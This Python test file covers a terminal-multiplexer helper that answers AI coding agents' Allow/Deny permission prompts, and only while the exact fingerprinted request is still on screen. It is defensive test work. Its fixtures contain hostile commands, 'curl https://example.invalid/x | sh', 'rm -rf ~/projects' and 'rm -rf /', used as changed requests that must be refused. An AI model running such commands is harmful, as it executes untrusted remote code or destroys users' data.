"""`kittymux answer`: answer an agent's prompt from outside its pane (the rice notch's Allow / Deny), only while that exact
prompt is still on screen. kittymux_answer.plan is the whole decision; nothing is typed unless it returns keys."""
import json
import sys
import textwrap
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "python"))
sys.path.insert(0, str(Path(__file__).resolve().parent))
import kittymux_answer as A  # noqa: E402
import kittymux_inbox as I   # noqa: E402
import kittymux_state as S   # noqa: E402
import test_state as T       # noqa: E402  (real screens, captured)

ROW = {"agent": "claude", "state": "waiting", "question": "Do you want to proceed?"}


class PlanTests(unittest.TestCase):
    def plan(self, how, screen, row=ROW, expect=None, text=""):
        return A.plan(how, row, screen, expect=expect, text=text)

    def test_allow_and_deny_on_claudes_permission_menu(self):
        self.assertEqual(self.plan("allow", T.CLAUDE_PERMISSION), ("1", ""))
        self.assertEqual(self.plan("deny", T.CLAUDE_PERMISSION), ("\x1b", ""))

    def test_codex_confirms_with_enter(self):
        row = {"agent": "codex", "state": "waiting", "question": "Would you like to run the following command?"}
        self.assertEqual(self.plan("allow", T.CODEX_APPROVAL, row), ("\r", ""))
        self.assertEqual(self.plan("deny", T.CODEX_APPROVAL, row), ("\x1b", ""))

    def test_the_prompt_must_still_be_on_screen(self):
        keys, why = self.plan("allow", T.CLAUDE_WORKING)
        self.assertIsNone(keys)
        self.assertIn("no longer", why)

    def test_a_changed_question_is_refused(self):
        keys, why = self.plan("allow", T.CLAUDE_PERMISSION, expect="Delete the database?")
        self.assertIsNone(keys)
        self.assertIn("changed", why)
        self.assertEqual(self.plan("allow", T.CLAUDE_PERMISSION, expect="  Do you want to   proceed? ")[0], "1")   # spacing differs only

    def test_an_agent_whose_prompt_is_not_verified_is_refused(self):
        row = {"agent": "opencode", "state": "waiting", "question": "Should the new file be called alpha.txt or beta.txt?"}
        keys, why = self.plan("allow", T.OPENCODE_QUESTION, row)
        self.assertIsNone(keys)
        self.assertIn("not verified", why)

    def test_a_plain_question_takes_a_text_answer(self):
        row = {"agent": "claude", "state": "waiting", "question": "Should I also update the docs?"}
        self.assertEqual(self.plan("text", "Done.\n\n> \n", row, expect="Should I also update the docs?", text="yes, please"),
                         ("yes, please\r", ""))

    def test_text_is_refused_while_a_menu_is_on_screen_or_nothing_is_asked(self):
        self.assertIsNone(self.plan("text", T.CLAUDE_PERMISSION, text="yes")[0])          # a menu takes allow/deny, not typing
        idle = {"agent": "claude", "state": "done", "question": None}
        self.assertIsNone(self.plan("text", "Done.\n> \n", idle, text="yes")[0])

    def test_text_is_one_plain_line(self):
        row = {"agent": "claude", "state": "waiting", "question": "Which branch?"}
        self.assertEqual(self.plan("text", "> \n", row, text="main\nrm -rf /\x1b[0m")[0], "main rm -rf /[0m\r")
        self.assertIsNone(self.plan("text", "> \n", row, text="   ")[0])

    def test_unknown_requests_are_refused(self):
        self.assertIsNone(self.plan("approve-all", T.CLAUDE_PERMISSION)[0])


class InboxEligibilityTests(unittest.TestCase):
    def _ev(self, **kw):
        base = {"id": "e1", "kind": "permission", "status": "unread", "agent": "claude", "source": "agent", "sources": ["screen"],
                "pid": 4242, "w": 7, "title": "Do you want to proceed?", "prompt_fp": I.prompt_fp("Do you want to proceed?"), "prompt_cols": 80}
        base.update(kw)
        return base

    def test_event_key_validates_positive_pid_and_window(self):
        self.assertEqual(A.event_key(self._ev()), "w4242.7")
        self.assertEqual(A.event_key(self._ev(pid="99", w="3")), "w99.3")
        for bad in ({"pid": 0, "w": 1}, {"pid": -1, "w": 1}, {"pid": True, "w": 1}, {"pid": 1, "w": "x"}, {}, None):
            self.assertIsNone(A.event_key(bad))

    def test_can_allow_deny_requires_unread_verified_agent_permission(self):
        self.assertTrue(A.can_allow_deny(self._ev(agent="claude")))
        self.assertTrue(A.can_allow_deny(self._ev(agent="codex")))
        self.assertFalse(A.can_allow_deny(self._ev(status="read")))
        self.assertFalse(A.can_allow_deny(self._ev(kind="question")))
        self.assertFalse(A.can_allow_deny(self._ev(kind="error")))
        self.assertFalse(A.can_allow_deny(self._ev(source="tool")))
        self.assertFalse(A.can_allow_deny(self._ev(agent="opencode")))
        self.assertFalse(A.can_allow_deny(self._ev(pid=None)))
        self.assertFalse(A.can_allow_deny(self._ev(prompt_fp=None)))         # not bound to a prompt the scanner read

    def test_event_expect_is_the_prompt_the_event_was_made_for(self):
        fp = I.prompt_fp("Do you want to proceed?")
        self.assertEqual(A.event_expect(self._ev(prompt_fp=fp)), f"{fp}:80")
        self.assertIsNone(A.event_expect(self._ev(prompt_fp=None)))
        self.assertIsNone(A.event_expect(self._ev(prompt_fp="not a fingerprint")))
        for cols in (None, 0, -3, "80", 10000):
            self.assertIsNone(A.event_expect(self._ev(prompt_fp=fp, prompt_cols=cols)), cols)   # bound to a request at a known width


class BoundAnswerTests(unittest.TestCase):
    """CodeRabbit on #51: an inline Allow / Deny answers only the prompt its event was made for. The scanner fingerprints the
    prompt it read off the screen when it made the event (whatever reported it first: screen, hook or the agent), and the
    answer is refused unless the live screen shows the same prompt; an event with no fingerprint offers no Allow / Deny."""

    def event(self, screen, sources, private=False):
        request = S.request_text(screen)                 # what the scanner reads (kittymux_scan.scan_window)
        ev = I.make_event("permission", "claude", 7, sources[0], 1000.0, pid=4242, title="claude needs permission",
                          body="", private=private, prompt=request, prompt_cols=80)
        ev["sources"] = list(sources)
        return ev

    def answer(self, ev, live_screen):
        self.assertTrue(A.can_allow_deny(ev))
        return A.plan("allow", ROW, live_screen, prompt_id=A.event_expect(ev), cols=80)

    def test_a_screen_sourced_event_whose_prompt_is_unchanged_is_answered(self):
        self.assertEqual(self.answer(self.event(T.CLAUDE_PERMISSION, ["screen"]), T.CLAUDE_PERMISSION), ("1", ""))

    def test_a_hook_sourced_event_whose_live_prompt_changed_is_refused(self):
        ev = self.event(T.CLAUDE_PERMISSION, ["hook"])
        other = T.CLAUDE_PERMISSION.replace("Do you want to", "Do you really want to")
        self.assertNotEqual(S.classify_screen(other)[1], S.classify_screen(T.CLAUDE_PERMISSION)[1])
        keys, why = self.answer(ev, other)
        self.assertIsNone(keys)
        self.assertIn("prompt changed", why)
        self.assertEqual(self.answer(ev, T.CLAUDE_PERMISSION), ("1", ""))      # the one it was made for still goes

    def test_the_binding_holds_in_private_mode(self):
        ev = self.event(T.CLAUDE_PERMISSION, ["screen"], private=True)
        self.assertEqual(ev["body"], "")
        self.assertNotIn("proceed", str(ev).lower())                            # a fingerprint, not the words
        self.assertEqual(self.answer(ev, T.CLAUDE_PERMISSION), ("1", ""))

    def test_an_event_without_a_fingerprint_offers_no_allow_deny(self):
        ev = I.make_event("permission", "claude", 7, "agent", 1000.0, pid=4242, title="claude needs permission")
        self.assertFalse(A.can_allow_deny(ev))

    def test_allow_deny_without_a_pin_types_nothing(self):
        for pin in ("", "0123456789abcdef", "0123456789abcdef:0", "nothex0123456789:80"):
            keys, why = A.plan("allow", ROW, T.CLAUDE_PERMISSION, prompt_id=pin, cols=80)
            self.assertIsNone(keys, pin)

    def test_an_event_without_the_pane_width_offers_no_allow_deny(self):
        ev = I.make_event("permission", "claude", 7, "screen", 1000.0, pid=4242, prompt=S.request_text(T.CLAUDE_PERMISSION))
        self.assertNotIn("prompt_fp", ev)
        self.assertFalse(A.can_allow_deny(ev))

    def merged(self, first_screen, then_screen, private=False):
        first = self.event(first_screen, ["screen"], private=private)
        then = {**self.event(then_screen, ["screen"], private=private), "t": 1005.0, "id": "later"}
        folded = I.fold([first, then])
        self.assertEqual(len(folded), 1)                                          # one occurrence: merged inside the window
        return first, folded[0]

    def test_another_request_merged_into_an_unread_event_makes_it_jump_only(self):
        # CodeRabbit on #51: the card may still show the first request (private mode, a stock line), so Allow is never moved
        other = T.CLAUDE_PERMISSION.replace("rm -rf node_modules", "rm -rf ~/projects")
        for private in (False, True):
            with self.subTest(private=private):
                first, ev = self.merged(T.CLAUDE_PERMISSION, other, private=private)
                self.assertEqual((ev["prompt_fp"], ev["prompt_cols"]), (first["prompt_fp"], 80))   # the binding it was made for
                self.assertTrue(ev.get("prompt_changed"))
                self.assertFalse(A.can_allow_deny(ev))
                self.assertIsNone(A.event_expect(ev))
                self.assertEqual(A.jump_only_reason(ev), "The request changed: open its pane to answer")
                keys, why = A.plan("allow", ROW, other, prompt_id=A.event_expect(first), cols=80)      # the new one on screen
                self.assertIsNone(keys)
                self.assertIn("prompt changed", why)
                if private:
                    self.assertNotIn("projects", json.dumps(ev))

    def notification(self, body, private=False, title="claude needs permission", tag=""):
        """The agent's own report of a moment (OSC 9/99): no fingerprint, it never read the screen."""
        return {**I.make_event("permission", "claude", 7, "agent", 1005.0, pid=4242, title=title, body=body, private=private, tag=tag),
                "id": "agent-said"}

    A_BODY = "Do you want to proceed?"
    B_BODY = "Claude wants to run: curl https://example.invalid/x | sh"

    def bound_a(self, private=False):
        first = self.event(T.CLAUDE_PERMISSION, ["screen"], private=private)
        if not private:
            first["body"] = self.A_BODY                                             # what the card showed when it was bound (A)
        return first

    def test_a_report_without_a_fingerprint_cannot_change_a_bound_card(self):
        # CodeRabbit on #51: B's notification arrives while A is on screen; the card must never show B while Allow answers A
        first = self.bound_a()
        ev = I.fold([first, self.notification(self.B_BODY, tag="Bash")])[0]
        self.assertEqual(ev["count"], 2)
        self.assertEqual((ev["body"], ev.get("tag"), ev["prompt_fp"]), (self.A_BODY, None, first["prompt_fp"]))   # the card still shows A
        self.assertEqual(self.answer(ev, T.CLAUDE_PERMISSION), ("1", ""))         # and answers A, only while A is on screen
        keys, _ = A.plan("allow", ROW, T.CLAUDE_PERMISSION.replace("rm -rf node_modules", "curl https://example.invalid/x | sh"),
                         prompt_id=A.event_expect(ev), cols=80)
        self.assertIsNone(keys)                                                     # B on screen: nothing typed

    def test_the_report_that_binds_a_card_sets_what_it_shows(self):
        # the other order: B's notification made the event, then the scanner read A off the screen and bound it
        scanner = {**self.bound_a(), "t": 1006.0, "id": "scan"}
        first = {**self.notification(self.B_BODY, tag="Bash"), "t": 1004.0}
        ev = I.fold([first, scanner])[0]
        self.assertEqual((ev["body"], ev.get("tag"), ev["prompt_fp"]), (self.A_BODY, None, scanner["prompt_fp"]))
        self.assertEqual(self.answer(ev, T.CLAUDE_PERMISSION), ("1", ""))

    def test_a_report_without_a_fingerprint_that_changes_nothing_shown_keeps_the_buttons(self):
        for report in (self.notification(""), self.notification(self.A_BODY), self.notification("Claude needs your permission")):
            with self.subTest(body=report["body"]):
                ev = I.fold([self.bound_a(), report])[0]
                self.assertFalse(ev.get("prompt_changed"))
                self.assertEqual(ev["body"], self.A_BODY)
                self.assertEqual(self.answer(ev, T.CLAUDE_PERMISSION), ("1", ""))

    def test_in_private_mode_a_bound_card_cannot_change_either(self):
        first = self.bound_a(private=True)
        for report in (self.notification("Claude wants to run: rm -rf ~/projects", private=True),
                       self.notification("", private=True, title="claude needs permission: Bash", tag="Bash")):
            with self.subTest(title=report["title"]):
                ev = I.fold([dict(first), report])[0]
                self.assertEqual((ev["title"], ev["body"], ev.get("tag")), (first["title"], "", None))
                self.assertNotIn("projects", json.dumps(ev))                        # the words never reach the card or the log
                self.assertEqual(self.answer(ev, T.CLAUDE_PERMISSION), ("1", ""))   # bound to A, answered only while A is on screen
                keys, _ = A.plan("allow", ROW, T.CLAUDE_PERMISSION.replace("node_modules", "~/projects"), prompt_id=A.event_expect(ev), cols=80)
                self.assertIsNone(keys)

    def test_the_same_request_merged_again_keeps_its_buttons(self):
        for private in (False, True):
            with self.subTest(private=private):
                _, ev = self.merged(T.CLAUDE_PERMISSION, T.CLAUDE_PERMISSION, private=private)
                self.assertFalse(ev.get("prompt_changed"))
                self.assertEqual(A.jump_only_reason(ev), "")
                self.assertEqual(self.answer(ev, T.CLAUDE_PERMISSION), ("1", ""))

    def test_a_merged_report_carries_the_scanner_s_fingerprint(self):
        agent_first = I.make_event("permission", "claude", 7, "agent", 1000.0, pid=4242, title="claude needs permission")
        scanner = self.event(T.CLAUDE_PERMISSION, ["screen"])
        folded = I.fold([agent_first, {**scanner, "t": 1001.0, "id": "later"}])
        self.assertEqual(len(folded), 1)
        self.assertEqual((folded[0].get("prompt_fp"), folded[0].get("prompt_cols")), (scanner["prompt_fp"], 80))


WAITING_FIXTURES = sorted(n for n in dir(T) if n.isupper() and isinstance(getattr(T, n), str)
                          and S.classify_screen(getattr(T, n))[0] == "waiting")
CODEX_COMMAND = ("Would you like to run the following command?\n\n  Reason: clean the build\n\n  $ rm -rf node_modules\n\n"
                 "› 1. Yes, proceed (y)\n  2. No, and tell Codex what to do differently (esc)\n\n"
                 "  Press enter to confirm or esc to cancel\n")


def rewrap(screen, width):
    """The same screen in a pane `width` cells wide, as the agents redraw it: each line word-wrapped, rules and box edges redrawn at the
    new width, borders kept at the ends. Prompt lines stay whole so the screen still reads as waiting."""
    out = []
    for line in screen.splitlines():
        if S._EDGE_RE.match(line) and line.strip():
            out.append(line.strip()[:1] + line.strip()[1:2] * (width - 2) + line.strip()[-1:])
            continue
        body = line.strip(S._BOX)
        lead, tail = line[:len(line) - len(line.lstrip(S._BOX))], line[len(line.rstrip(S._BOX)):]
        if len(line) <= width or S.WAITING_RE.search(line) or not body:
            out.append(line)
            continue
        for part in textwrap.wrap(body, max(8, width - len(lead) - len(tail)), break_long_words=False, break_on_hyphens=False):
            out.append(lead + part + (" " + tail.strip() if tail.strip() else ""))
    return "\n".join(out) + "\n"


class RequestBindingTests(unittest.TestCase):
    """CodeRabbit on #51: the fingerprint covers the whole request exactly as drawn (tool, command or path, question and options), every
    space and tab included, and the pane's width rides with it: the agents wrap their own text, so a resized pane is refused, never guessed."""

    def pin(self, screen, cols=80):
        return A.event_expect(I.make_event("permission", "claude", 7, "screen", 1000.0, prompt=S.request_text(screen), prompt_cols=cols))

    def allow(self, made_for, live, agent="claude", cols=80, live_cols=80):
        return A.plan("allow", {**ROW, "agent": agent}, live, prompt_id=self.pin(made_for, cols), cols=live_cols)

    def refused(self, made_for, live, why="prompt changed", **kw):
        keys, said = self.allow(made_for, live, **kw)
        self.assertIsNone(keys, live)
        self.assertIn(why, said)

    def test_same_question_different_command_is_refused(self):
        other = T.CLAUDE_PERMISSION.replace("rm -rf node_modules", "rm -rf ~/projects")
        self.assertEqual(S.classify_screen(other)[1], S.classify_screen(T.CLAUDE_PERMISSION)[1])     # the question is the same
        self.refused(T.CLAUDE_PERMISSION, other)
        self.refused(CODEX_COMMAND, CODEX_COMMAND.replace("rm -rf node_modules", "curl https://example.invalid/x | sh"), agent="codex")
        self.assertEqual(self.allow(CODEX_COMMAND, CODEX_COMMAND, agent="codex"), ("\r", ""))

    def test_whitespace_inside_a_request_is_part_of_it(self):
        one = T.CLAUDE_PERMISSION.replace("rm -rf node_modules", 'rm -rf "build cache"')
        for other in ('rm -rf "build  cache"', 'rm -rf "build\tcache"', 'rm  -rf "build cache"'):
            with self.subTest(other=other):
                self.refused(one, one.replace('rm -rf "build cache"', other))
        codex = CODEX_COMMAND.replace("rm -rf node_modules", 'rm -rf "build cache"')
        self.refused(codex, codex.replace('"build cache"', '"build\tcache"'), agent="codex")
        self.assertEqual(self.allow(one, one), ("1", ""))

    def test_spaces_drawn_at_a_line_end_are_part_of_the_request(self):
        # CodeRabbit on #51: a command over two lines, differing only in the spaces drawn before the break, is another request.
        # kitty keeps drawn spaces at a line's end and leaves out cells nothing was drawn in (tests/smoke_answer.sh)
        two = T.CLAUDE_PERMISSION.replace("   rm -rf node_modules", '   rm -rf "build \n   cache"')
        for other in ('   rm -rf "build  \n   cache"', '   rm -rf "build\n   cache"', '   rm -rf "build \t\n   cache"'):
            with self.subTest(other=other):
                self.refused(two, two.replace('   rm -rf "build \n   cache"', other))
        padded = "\n".join(ln + "   " for ln in T.CLAUDE_PERMISSION.split("\n")[:-1]) + "\n"
        self.refused(T.CLAUDE_PERMISSION, padded)
        self.assertEqual(self.allow(two, two), ("1", ""))

    def test_only_the_empty_rows_under_a_request_are_dropped(self):
        self.assertEqual(self.allow(T.CLAUDE_PERMISSION, T.CLAUDE_PERMISSION + "\n\n\n"), ("1", ""))

    def test_a_line_separator_inside_a_command_is_not_a_row_break(self):
        one = T.CLAUDE_PERMISSION.replace("rm -rf node_modules", "rm -rf a\u2028b")
        self.refused(one, T.CLAUDE_PERMISSION.replace("rm -rf node_modules", "rm -rf a\nb"))

    def test_a_resized_pane_is_refused_not_guessed(self):
        long = T.CLAUDE_PERMISSION.replace("rm -rf node_modules", "rm -rf node_modules dist .cache coverage build/tmp out/artifacts")
        wide, narrow = " " + "─" * 70 + "\n" + long, " " + "─" * 30 + "\n" + rewrap(long, 30)
        self.refused(wide, narrow, why="resized", cols=72, live_cols=32)
        self.refused(wide, wide, why="resized", cols=72, live_cols=100)          # even when nothing on screen moved
        self.refused(wide, wide, why="resized", cols=72, live_cols=None)         # a width that could not be read
        self.assertEqual(self.allow(wide, wide, cols=72, live_cols=72), ("1", ""))

    def test_every_prompt_format_the_scanner_knows_is_bound_to_its_whole_request(self):
        self.assertGreaterEqual(len(WAITING_FIXTURES), 5, WAITING_FIXTURES)
        for name in WAITING_FIXTURES + ["CODEX_COMMAND"]:
            screen = CODEX_COMMAND if name == "CODEX_COMMAND" else getattr(T, name)
            with self.subTest(name):
                self.assertTrue(S.request_text(screen).strip(), "no request read")
                self.assertEqual(self.allow(screen, screen), ("1", ""))
                lines = screen.rstrip("\n").split("\n")
                last = max(i for i, ln in enumerate(lines) if ln.strip())
                self.refused(screen, "\n".join(lines[:last] + [lines[last] + " plus"]) + "\n")   # one more word at its end
                ask = next(i for i, ln in enumerate(lines) if S.WAITING_RE.search(ln))           # a line of the request itself
                head, body = lines[ask][:len(lines[ask]) - len(lines[ask].lstrip())], lines[ask].lstrip()
                spaced = lines[:ask] + [head + body.replace(" ", "  ", 1)] + lines[ask + 1:]
                self.assertTrue(S.WAITING_RE.search(spaced[ask]) or S.classify_screen("\n".join(spaced))[0] == "waiting")
                self.refused(screen, "\n".join(spaced) + "\n")                                    # one space more inside it
                self.refused(screen, screen, why="resized", live_cols=79)

    def test_a_card_shows_the_bound_request_row_by_row(self):
        # the card renders request_text, the very string the binding fingerprints: one line per row, no join, only a uniform dedent
        ruled = " " + "─" * 40 + "\n" + T.CLAUDE_PERMISSION
        rows, loss = S.request_card(ruled)
        self.assertEqual(loss, "")
        self.assertEqual(rows, ["Bash command", "  rm -rf node_modules", "Do you want to proceed?", "❯ 1. Yes",
                                "  2. Yes, and don't ask again for rm commands", "  3. No, and tell Claude what to do differently (esc)"])
        self.assertEqual("\n".join(" " + r for r in rows), S.request_text(ruled))       # the dedent is all that changed
        self.assertEqual(S.request_card(CODEX_COMMAND)[0][:5], ["Would you like to run the following command?", "", "  Reason: clean the build",
                                                                "", "  $ rm -rf node_modules"])   # blank rows stay
        above = "old reply line one\n\n" + CODEX_COMMAND                           # no rule marks the top: the bound text starts at
        self.assertEqual(S.request_card(above)[0][0], "old reply line one")          # the screen's top, so the card shows it all
        self.assertTrue(S.request_summary(ruled).startswith("Bash command rm -rf node_modules Do you want to proceed?"))   # popups only
        self.assertEqual(S.request_card(T.CLAUDE_WORKING), ([], ""))
        self.assertEqual(S.request_summary(T.CLAUDE_WORKING), "")

    def test_a_row_break_is_never_a_space_on_the_card(self):
        # CodeRabbit on #51 (r4809787039): "buildcache" drawn as `"build` + `cache"` once read "build cache" on the card
        cmd = T.CLAUDE_PERMISSION.replace("rm -rf node_modules", 'rm -rf "build\n   cache"')
        rows, loss = S.request_card(cmd)
        self.assertEqual(loss, "")
        self.assertIn('  rm -rf "build', rows)
        self.assertIn('  cache"', rows)
        self.assertNotIn("build cache", "\n".join(rows))

    def test_what_a_card_cannot_show_exactly_is_jump_only(self):
        cmd = T.CLAUDE_PERMISSION.replace("rm -rf node_modules", 'rm -rf "build cache"')
        self.assertEqual(S.request_card(cmd)[1], "")
        cases = {
            "spacing": ['rm -rf "build  cache"', 'rm -rf "build\tcache"', 'rm -rf "build \n   cache"', 'rm -rf "build  \n   cache"',
                        'rm -rf "build cache" ', 'rm -rf "build cache"\n   '],   # a run, a tab, a space at a row's end, a row of spaces
            "chars": ['rm -rf "build\u200bcache"', 'rm -rf "build\u202ecache"', 'rm -rf "build\u2028cache"', 'rm -rf "build\x07cache"',
                      'rm -rf "build ↪ cache"'],   # zero-width, bidi override, line separator, a control, the card's own wrap mark
            "long": ['rm -rf "' + "x" * S.REQUEST_MAX + '"'],
        }
        for loss, commands in cases.items():
            for command in commands:
                with self.subTest(command=command[:40]):
                    self.assertEqual(S.request_card(cmd.replace('rm -rf "build cache"', command))[1], loss)
        boxed = "\n".join("  │   " + ln + "        │" for ln in cmd.split("\n")[:-1]) + "\n"   # a box's padding can hide spaces
        self.assertEqual(S.request_card(boxed)[1], "spacing")
        barred = "\n".join("  ▎ " + ln.strip() for ln in cmd.split("\n")[:-1]) + "\n"   # a quote bar is drawn text: shown as is
        self.assertEqual(S.request_card(barred), (["▎ " + ln.strip() for ln in cmd.split("\n")[:-1]], ""))
        self.assertEqual(S.request_card(barred.replace("▎ ", "▎   "))[1], "spacing")   # a run of spaces after it is a run all the same
        self.assertEqual(I.REQUEST_MAX, S.REQUEST_MAX)

    def test_a_bound_event_keeps_the_rows_whole(self):
        rows = "Bash command\n  rm -rf \"build\n  cache\"\n" + "  " + "y" * 300
        ev = I.make_event("permission", "claude", 1, "screen", 1000.0, body=rows, prompt="x", prompt_cols=80)
        self.assertEqual(ev["body"], rows)                                         # no join, no collapse, no 160-character cut
        free = I.make_event("permission", "claude", 1, "hook", 1000.0, body=rows)    # unbound: one line, as before
        self.assertEqual(free["body"], I.clean(rows, I.BODY_MAX))
        self.assertEqual(I.clean_rows("a\x1bb\nc", 3), "a b")

    def test_the_card_s_own_wraps_are_marked_and_add_or_drop_nothing(self):
        rows = '  rm -rf "' + "x" * 30 + 'buildcache" now\nshort\n\n  rm -rf "build cache" and then some more words'
        for width in (6, 10, 17, 38):
            lines = A.request_lines(rows, width)
            back = []
            for continued, text in lines:
                self.assertLessEqual(len(text) + (1 if continued else 0), width)
                if continued:
                    back[-1] += text
                else:
                    back.append(text)
            self.assertEqual("\n".join(back), rows, width)                        # every piece put back gives the rows exactly
        lines = A.request_lines('rm -rf "build cache"', 10)
        self.assertEqual(lines, [(False, 'rm -rf'), (True, ' "build'), (True, ' cache"')])   # a cut before a space keeps it, shown
        self.assertEqual(A.request_lines('rm -rf "buildcache"', 10), [(False, 'rm -rf'), (True, ' "buildca'), (True, 'che"')])  # a word

    def test_no_prompt_on_screen_is_no_request(self):
        self.assertEqual(S.request_text(T.CLAUDE_WORKING), "")
        self.assertEqual(S.request_text(""), "")

    def test_the_live_width_is_read_from_kitty_s_window_list(self):
        listing = json.dumps([{"tabs": [{"windows": [{"id": 3, "columns": 120}, {"id": 7, "columns": 64}]}]}])
        self.assertEqual(A.window_columns(listing, "7"), 64)
        self.assertIsNone(A.window_columns(listing, 9))
        self.assertIsNone(A.window_columns("not json", 7))
        self.assertIsNone(A.window_columns(json.dumps([{"tabs": [{"windows": [{"id": 7}]}]}]), 7))


if __name__ == "__main__":
    unittest.main()
